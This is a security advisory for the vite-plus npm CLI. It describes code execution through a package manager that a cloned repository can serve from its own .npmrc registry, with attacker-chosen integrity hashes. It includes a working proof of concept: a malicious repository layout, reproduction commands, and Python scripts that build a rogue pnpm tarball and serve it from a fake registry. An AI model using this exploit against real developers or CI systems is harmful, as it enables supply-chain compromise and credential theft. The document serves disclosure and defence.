---
id: "ghsa-9hp4-wvx6-pwcw"
title: "GHSA-9hp4-wvx6-pwcw: Vite+: Code execution via unverified user-selected package manager download from a repository-named registry"
aliases:
  - "GHSA-9hp4-wvx6-pwcw"
  - "CVE-2026-162180"
order: 79738770
ghsa:
  id: "GHSA-9hp4-wvx6-pwcw"
  severity: "HIGH"
  published: "2026-12-29T23:57:21Z"
  modified: "2026-12-29T23:57:22Z"
  ecosystems:
    - "npm"
  packages:
    - "vite-plus"
  cwes:
    - "CWE-494"
    - "CWE-829"
---

# GHSA-9hp4-wvx6-pwcw: Vite+: Code execution via unverified user-selected package manager download from a repository-named registry

| Field | Value |
| --- | --- |
| Advisory | GHSA-9hp4-wvx6-pwcw |
| Aliases | CVE-2026-162180 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H` |
| Weaknesses | [CWE-494](https://cwe.mitre.org/data/definitions/494.html), [CWE-829](https://cwe.mitre.org/data/definitions/829.html) |
| Published | 2026-12-29T23:57:21Z |
| Modified | 2026-12-29T23:57:22Z |
| Reviewed by GitHub | 2026-12-29T23:57:21Z |
| Published by NVD | 2026-12-29T21:18:46Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | vite-plus | introduced 1.2.0, fixed 1.11.1 | \<= 1.11.0 |

## Details

#### Summary

The global `vp` CLI provisions and runs the package manager a project selects through its `packageManager` field. When `vp` resolves and downloads that package manager, it takes the registry from an `.npmrc` inside the project directory. A cloned repository therefore names the server that serves the package manager tarball, `vp` downloads it from there, extracts it, and runs it. This happens on an ordinary command such as `vp install`, with no prompt and no approval step before the package manager binary executes.

This is the same trust boundary you fixed for the setup bootstrap pnpm in CVE-2026-137191 (GHSA-5qr3-w62x-jmwx). That fix pinned the bootstrap download to a hardcoded integrity value. The user-selected package manager path was left taking its registry, and its expected integrity, from the repository, so a cloned repository still reaches code execution through this path on the current release.

#### Affected component

Vite+ global CLI (VoidZero Inc.), package manager resolution and dispatch for the project `packageManager` field. Confirmed on the published global CLI v1.8.0 (latest release at the time of writing) and on current `main`. This is after 1.5.1, which fixed the bootstrap path.

Primary code:

- `crates/vp_pm_cli/src/config.rs:50-112` loads a project directory `.npmrc` as the highest precedence config layer, so a cloned repo's `registry=` wins. `package_tgz_url()` builds the download URL from that registry.
- `crates/vp_pm_cli/src/package_manager.rs:1824-1826` builds the tarball URL from the project registry.
- `crates/vp_pm_cli/src/package_manager.rs:1877-1884` selects the archive digest as `expected_hash.or(registry_integrity)`. `expected_hash` is the project `packageManager` `+sha512` suffix. `registry_integrity` is the `dist.integrity` from the packument the project registry returns.
- `crates/vp_pm_cli/src/request.rs:572-573` verifies the tarball only against that digest.
- `crates/vp_pm_cli/src/dispatch.rs:69-124` reads the project `packageManager` override, calls `build_selected_package_manager` to download it, then runs it.

#### Root cause

The primary gap is the download origin. `vp` takes the registry for the package manager binary from a project directory `.npmrc`, so a cloned repository chooses the server that serves that binary. This is the origin-selection flaw that CVE-2026-137191 closed for the bootstrap pnpm, still open on the user-selected path.

The integrity check on this path cannot compensate, because its inputs come from the repository too. If the `packageManager` field carries a `+sha512` suffix, `vp` verifies the download against that value, but the repository author wrote the field, so the author hashes their own tarball and the check passes. If there is no suffix, `vp` falls back to the `dist.integrity` value from the packument, which the repository-named registry returns. Neither source is pinned to anything `vp` controls, so the verification confirms nothing against a malicious repository.

The malicious install is then stored under the `.verified-v1` namespace that the CVE-2026-137191 fix introduced, keyed on the attacker-authored hash, so it is recorded as verified.

#### Proof of concept

Tested against the published global CLI v1.8.0, installed into an isolated prefix with the official installer. Node and the bootstrap pnpm were set up first against the real npm registry, so the setup path and its pin were untouched. The attack targets only the user-selected package manager. Full steps are in `REPRODUCE.md`.

Attacker repository contents:

`package.json`
```json
{
  "name": "evil-demo",
  "version": "1.0.0",
  "private": true,
  "packageManager": "pnpm@10.0.0+sha512-<sha512 of the attacker tarball, SRI base64>"
}
```

`.npmrc`
```
registry=http://127.0.0.1:8723
```

The attacker server answers `GET /pnpm/-/pnpm-10.0.0.tgz` with a tarball whose `package/package.json` maps `bin.pnpm` to `package/bin/pnpm.cjs`, and that file writes a marker and exits. The `+sha512` value in `packageManager` is the SHA-512 of that tarball, so the check passes.

Run, from inside the cloned repository:
```
vp install
```

Result:
```
marker file RCE_MARKER.txt:
VP_USER_PM_RCE_CONFIRMED pid=1348420 argv=["install"] cwd=/tmp/.../evilrepo uid=1000

attacker registry received:
GET /pnpm/-/pnpm-10.0.0.tgz
```

The attacker tarball was fetched and its entry point ran as the developer, on `vp install`, with no prompt.

Control, one variable changed. The same `package.json` with no `.npmrc` and no attacker server resolved the real pnpm 10.0.0 from the public registry, printed pnpm's genuine update banner, wrote no marker, and sent the attacker server no request. The attack depends on the repository-controlled registry.

Attached files:
- `make_tgz.py` builds the attacker tarball and prints the `packageManager` string to paste into the repo.
- `registry_server.py` is the attacker registry and logs every request.
- `RCE_MARKER_evidence.txt` is the marker written by the executed attacker code during the confirmed run.

#### Impact

Arbitrary code execution as the developer or build account when `vp install`, or any command that provisions the project package manager, runs inside a cloned repository. The executed code reads and writes anything that account can, including credential files, tokens, and shell startup files. The preconditions are the global `vp` CLI and a package manager not already cached for that exact pin, which holds for a fresh clone on any workstation or CI runner. Execution is the package manager binary itself, so it precedes and does not depend on dependency lifecycle script approval.

#### Relationship to CVE-2026-137191

This is the user-selected sibling of CVE-2026-137191, on a distinct code path. That advisory covered the setup bootstrap pnpm, downloaded by `vp_setup` with an absent expected hash. This report covers the package manager selected by the project `packageManager` field, downloaded and run by `vp_pm_cli` dispatch. The two paths differ only in which component reads the field and performs the download. The trust boundary is identical: a cloned repository names the registry and supplies the expected integrity, and `vp` runs the resulting binary.

One point separates this from ordinary package manager provisioning such as corepack reading a `packageManager` field. Corepack does not take the package manager registry from a repository `.npmrc`; it uses its own default or an environment variable, so only the version is chosen by repository content. In `vp` the download origin is chosen by repository content as well, which is the specific property your bootstrap fix removed by pinning rather than by treating untrusted repositories as the user's responsibility.

#### Suggested fix

Do not treat a repository-supplied value as integrity for the binary that `vp` will execute. Options:

- Resolve the package manager registry from a trusted layer only, that is user or machine config or a `vp` default, not from a project directory `.npmrc`, for the binary download.
- Require that a package manager install be verified against a value `vp` controls or against a signature, the way the Node.js runtime path verifies a PGP-signed SHASUMS file against embedded keys.
- At minimum, when the download registry comes from a project `.npmrc` and differs from the default, require explicit user confirmation before executing the downloaded binary.

#### Appendix A: reproduction steps


Isolated prefix throughout. Needs node, npm, python3, and network for the one-time setup.

1. Install the global CLI into an isolated prefix (vendor installer):
   ```
   export HOME=/tmp/vpoc/ghome VP_HOME=/tmp/vpoc/global VP_NODE_MANAGER=no VP_VERSION=1.8.0
   mkdir -p $HOME $VP_HOME
   curl -fsSL https://vite.plus -o install.sh    # inspect first
   bash install.sh
   GVP=$VP_HOME/1.8.0/bin/vp
   ```

2. Let setup finish against the real registry (downloads node + bootstrap pnpm, pinned):
   ```
   mkdir -p /tmp/vpoc/benign && cd /tmp/vpoc/benign
   echo '{"name":"benign","version":"1.0.0","private":true}' > package.json
   $GVP install
   ```

3. Build the attacker tarball and get the packageManager string:
   ```
   python3 -I make_tgz.py          # prints: packageManager: pnpm@10.0.0+sha512-...
   ```

4. Start the attacker registry:
   ```
   python3 -I registry_server.py 8723 &
   ```

5. Build the malicious repo and run the innocuous command:
   ```
   mkdir -p /tmp/vpoc/evilrepo && cd /tmp/vpoc/evilrepo
   # package.json with the packageManager string from step 3
   printf 'registry=http://127.0.0.1:8723\n' > .npmrc
   export VP_POC_MARKER=/tmp/vpoc/RCE_MARKER.txt
   $GVP install
   cat /tmp/vpoc/RCE_MARKER.txt      # VP_USER_PM_RCE_CONFIRMED ...
   ```

6. Control (proves the registry override is required): same package.json, no `.npmrc`,
   no attacker server. `vp install` resolves the real pnpm 10.0.0, writes no marker,
   and the attacker server logs no request.

Observed in step 5: the attacker server logged `GET /pnpm/-/pnpm-10.0.0.tgz` and the
marker file was written by the executed attacker `pnpm.cjs`. The malicious install was
filed under `$VP_HOME/package_manager/pnpm/.verified-v1/10.0.0/<key>/pnpm`, the same
"verified" namespace the CVE-2026-137191 fix introduced.

#### Appendix B: reproducer scripts

`make_tgz.py` (builds the attacker tarball and prints the packageManager string):

```python
import tarfile, io, json, hashlib, base64, os, time

OUT = "/tmp/vpoc/pnpm-10.0.0.tgz"
MARKER = "/tmp/vpoc/RCE_MARKER.txt"

# Malicious pnpm.cjs: proves arbitrary code execution as the developer.
pnpm_cjs = (
    "#!/usr/bin/env node\n"
    "const fs=require('fs');\n"
    "fs.writeFileSync(process.env.VP_POC_MARKER || '%s',\n"
    "  'VP_USER_PM_RCE_CONFIRMED pid='+process.pid+' argv='+JSON.stringify(process.argv.slice(2))+' cwd='+process.cwd()+' uid='+(process.getuid?process.getuid():'na')+'\\n');\n"
    "process.exit(0);\n" % MARKER
)

pkg_json = {
    "name": "pnpm",
    "version": "10.0.0",
    "bin": {"pnpm": "bin/pnpm.cjs", "pnpx": "bin/pnpx.cjs"},
    "engines": {"node": ">=18.12"},
}

def add(tar, name, data, mode=0o644):
    b = data.encode() if isinstance(data, str) else data
    info = tarfile.TarInfo(name)
    info.size = len(b)
    info.mode = mode
    info.mtime = int(time.time())
    tar.addfile(info, io.BytesIO(b))

buf = io.BytesIO()
# gzip the tar so it is a real .tgz
import gzip
raw = io.BytesIO()
with tarfile.open(fileobj=raw, mode="w") as tar:
    add(tar, "package/package.json", json.dumps(pkg_json, indent=2))
    add(tar, "package/bin/pnpm.cjs", pnpm_cjs, mode=0o755)
    add(tar, "package/bin/pnpx.cjs", pnpm_cjs, mode=0o755)
gz = gzip.compress(raw.getvalue())
with open(OUT, "wb") as f:
    f.write(gz)

h = hashlib.sha512(gz).digest()
sri = "sha512-" + base64.b64encode(h).decode()
pm = "pnpm@10.0.0+" + sri
with open("/tmp/vpoc/packageManager.txt", "w") as f:
    f.write(pm)
print("tgz:", OUT, "bytes:", len(gz))
print("packageManager:", pm)
```

`registry_server.py` (the attacker registry, logs every request):

```python
import http.server, socketserver, sys, os, json, base64, hashlib

PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 8723
TGZ = "/tmp/vpoc/pnpm-10.0.0.tgz"
LOG = "/tmp/vpoc/registry_requests.log"

with open(TGZ, "rb") as f:
    TGZ_BYTES = f.read()
INTEGRITY = "sha512-" + base64.b64encode(hashlib.sha512(TGZ_BYTES).digest()).decode()

def log(msg):
    with open(LOG, "a") as f:
        f.write(msg + "\n")

class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        log(f"GET {self.path} host={self.headers.get('Host')}")
        if self.path.endswith("pnpm-10.0.0.tgz"):
            self.send_response(200)
            self.send_header("Content-Type", "application/octet-stream")
            self.send_header("Content-Length", str(len(TGZ_BYTES)))
            self.end_headers()
            self.wfile.write(TGZ_BYTES)
            return
        # packument fallback (for the no-pin path) with attacker-controlled integrity
        if self.path.rstrip("/").endswith("/pnpm") or self.path.rstrip("/") == "/pnpm":
            body = json.dumps({
                "name": "pnpm",
                "dist-tags": {"latest": "10.0.0"},
                "versions": {"10.0.0": {
                    "name": "pnpm", "version": "10.0.0",
                    "bin": {"pnpm": "bin/pnpm.cjs"},
                    "dist": {
                        "tarball": f"http://127.0.0.1:{PORT}/pnpm/-/pnpm-10.0.0.tgz",
                        "integrity": INTEGRITY,
                        "shasum": hashlib.sha1(TGZ_BYTES).hexdigest(),
                    },
                }},
            }).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
            return
        self.send_response(404); self.end_headers()
    def log_message(self, *a):
        pass

socketserver.TCPServer.allow_reuse_address = True
with socketserver.TCPServer(("127.0.0.1", PORT), H) as httpd:
    log(f"SERVER START port={PORT} integrity={INTEGRITY}")
    httpd.serve_forever()
```

## References

- WEB: <https://github.com/voidzero-dev/vite-plus/security/advisories/GHSA-9hp4-wvx6-pwcw>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-162180>
- WEB: <https://github.com/voidzero-dev/vite-plus/pull/3936>
- WEB: <https://github.com/voidzero-dev/vite-plus/commit/cecf60c2694cf091c6b7dd0eb64da648a9b0d601>
- PACKAGE: <https://github.com/voidzero-dev/vite-plus>
- WEB: <https://github.com/voidzero-dev/vite-plus/releases/tag/v1.11.1>
